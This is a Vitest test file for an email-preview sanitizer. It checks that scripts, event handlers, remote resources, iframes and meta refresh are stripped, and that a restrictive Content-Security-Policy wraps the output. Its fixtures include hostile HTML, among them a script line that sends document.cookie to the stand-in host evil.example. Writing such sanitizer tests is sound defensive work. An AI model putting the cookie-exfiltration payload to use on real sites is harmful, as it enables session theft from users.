import { describe, expect, it } from "vitest";
import {
  PREVIEW_CSP,
  PREVIEW_CSP_WITH_IMAGES,
  buildPreviewDocument,
  stripActiveContent,
} from "./safe-preview";

describe("safe email preview", () => {
  it("removes scripts, handlers, remote resources and meta refresh", () => {
    const hostile = [
      '<p onclick="steal()">hi</p>',
      "<script>fetch('https://evil.example/?c='+document.cookie)</script>",
      '<img src="https://tracker.example/pixel.gif" onerror="x()">',
      '<link rel="stylesheet" href="https://evil.example/a.css">',
      '<meta http-equiv="refresh" content="0;url=https://evil.example">',
      '<iframe src="https://evil.example"></iframe>',
      '<a href="https://evil.example">link</a>',
      '<div style="background:url(https://evil.example/x.png)">x</div>',
      "<style>@import url(https://evil.example/a.css);</style>",
    ].join("");
    const out = stripActiveContent(hostile);
    expect(out).not.toMatch(/script|onclick|onerror|evil\.example|tracker|iframe|refresh|@import/i);
    expect(out).toContain("hi");
  });

  it("wraps the body in a document that forbids every request and base override", () => {
    const doc = buildPreviewDocument("<p>Hello</p>");
    expect(doc).toContain(`content="${PREVIEW_CSP}"`);
    expect(PREVIEW_CSP).toContain("default-src 'none'");
    expect(doc).toContain("<p>Hello</p>");
  });

  it("loads only the images, over https, for a design being edited", () => {
    const html = [
      '<img src="https://cdn.example/a.png" alt="A" onerror="x()">',
      '<img src="http://plain.example/b.png">',
      '<a href="https://link.example">link</a>',
      '<iframe src="https://frame.example"></iframe>',
      '<div style="background:url(https://css.example/x.png)">x</div>',
    ].join("");
    const doc = buildPreviewDocument(html, true);
    expect(doc).toContain('<img src="https://cdn.example/a.png" alt="A">');
    expect(doc).not.toMatch(/plain|link\.|frame|css|onerror/);
    expect(doc).toContain(`content="${PREVIEW_CSP_WITH_IMAGES}"`);
    expect(PREVIEW_CSP_WITH_IMAGES).toBe(
      PREVIEW_CSP.replace("img-src data:", "img-src https: data:"),
    );
    expect(buildPreviewDocument(html)).not.toContain("cdn.example");
  });
});
